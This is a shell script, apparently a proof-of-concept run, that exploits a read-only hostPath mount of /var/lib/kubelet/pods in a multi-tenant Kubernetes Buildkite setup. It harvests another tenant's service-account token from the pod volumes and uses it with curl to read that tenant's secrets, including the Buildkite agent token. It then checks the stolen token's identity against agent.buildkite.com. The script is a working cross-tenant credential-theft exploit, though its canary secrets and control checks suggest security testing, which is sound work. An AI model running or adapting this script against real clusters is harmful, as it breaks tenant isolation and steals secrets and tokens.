set +e
RUN_ID=20261208T142622Z
API=https://kubernetes.default.svc
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
echo MINCAP_BEGIN RUN_ID=$RUN_ID
echo POD_HOSTNAME=$(hostname)
echo SELF_NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
echo SELF_SA=$(kubectl auth whoami -o jsonpath='{.status.userInfo.username}' 2>/dev/null)
echo SELF_UIDGID=$(id -u):$(id -g)
echo "--- control: this pod's default SA reads org-C namespace (expect 403) ---"
kubectl get secret c-tenant-secret -n buildkite-c -o name 2>&1 | sed 's/^/DEFAULT_CROSSNS: /'
kubectl get secret agent-stack-k8s-secrets -n buildkite-c -o name 2>&1 | sed 's/^/DEFAULT_CROSSNS2: /'
echo "--- control: no hostPath, no host view ---"
echo PLAIN_KUBELET_DIRS=$(ls /var/lib/kubelet/pods 2>/dev/null | wc -l)
echo "--- caller-mounted read-only hostPath /var/lib/kubelet/pods (the only host access) ---"
echo MOUNTED_POD_DIRS=$(ls /pods 2>/dev/null | wc -l)
found=0
for f in /pods/*/volumes/kubernetes.io~projected/kube-api-access-*/token; do
  [ -f "$f" ] || continue
  payload=$(cut -d. -f2 "$f" | tr '_-' '/+')
  plen=$(printf %s "$payload" | wc -c)
  rem=$((plen % 4))
  [ "$rem" = 2 ] && payload="$payload=="
  [ "$rem" = 3 ] && payload="$payload="
  claims=$(printf '%s' "$payload" | base64 -d 2>/dev/null)
  sub=$(printf '%s' "$claims" | jq -r '.sub // empty' 2>/dev/null)
  ns=$(printf '%s' "$claims" | jq -r '."kubernetes.io".namespace // empty' 2>/dev/null)
  if [ -n "$sub" ]; then echo "TOKEN sub=$sub ns=$ns"; fi
  if [ "$sub" = "system:serviceaccount:buildkite-c:agent-stack-k8s-controller" ]; then
    cp "$f" /tmp/c.token
    found=1
  fi
done
echo XTENANT_TOKEN_FOUND=$found
if [ "$found" = 1 ]; then
  TOK=$(cat /tmp/c.token)
  echo C_TOKEN_SHA256=$(sha256sum /tmp/c.token | cut -d' ' -f1)
  echo "--- bearer-only SelfSubjectReview with the harvested tenant-C token ---"
  curl -sS --cacert "$CA" -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
    -d '{"apiVersion":"authentication.k8s.io/v1","kind":"SelfSubjectReview"}' \
    "$API/apis/authentication.k8s.io/v1/selfsubjectreviews" | jq -c '{username:.status.userInfo.username,groups:.status.userInfo.groups}'
  echo "--- bearer-only read of tenant-C namespace Secret (canary) ---"
  curl -sS --cacert "$CA" -H "Authorization: Bearer $TOK" \
    "$API/api/v1/namespaces/buildkite-c/secrets/c-tenant-secret" -o /tmp/c-canary.json
  echo C_CANARY_STATUS=$(jq -r '.kind // .message' /tmp/c-canary.json)
  echo C_TENANT_CANARY=$(jq -r '.data.C_TENANT_SECRET' /tmp/c-canary.json | base64 -d)
  echo "--- bearer-only read of tenant-C agent token Secret ---"
  curl -sS --cacert "$CA" -H "Authorization: Bearer $TOK" \
    "$API/api/v1/namespaces/buildkite-c/secrets/agent-stack-k8s-secrets" -o /tmp/c-agent.json
  jq -r '.data.BUILDKITE_AGENT_TOKEN' /tmp/c-agent.json | base64 -d > /tmp/c-agent-token
  chmod 600 /tmp/c-agent-token
  echo C_AGENT_TOKEN_BYTES=$(wc -c < /tmp/c-agent-token)
  echo C_AGENT_TOKEN_PREFIX=$(cut -c1-5 /tmp/c-agent-token)
  echo C_AGENT_TOKEN_SHA=$(sha256sum /tmp/c-agent-token | cut -d' ' -f1)
  echo "--- org-C agent token identity (Buildkite agent API) ---"
  curl -sS -H "Authorization: Token $(cat /tmp/c-agent-token)" https://agent.buildkite.com/v3/token -o /tmp/c-tokeninfo.json 2>/dev/null
  jq -c '{token_type:.token_type,organization_slug:.organization_slug,cluster_name:.cluster_name}' /tmp/c-tokeninfo.json
fi
echo "--- mount scope: this pod does not see host /etc ---"
echo POD_HOST_ETC_KUBERNETES=$(ls /etc/kubernetes/admin.conf 2>/dev/null | wc -l)
echo MINCAP_DONE RUN_ID=$RUN_ID
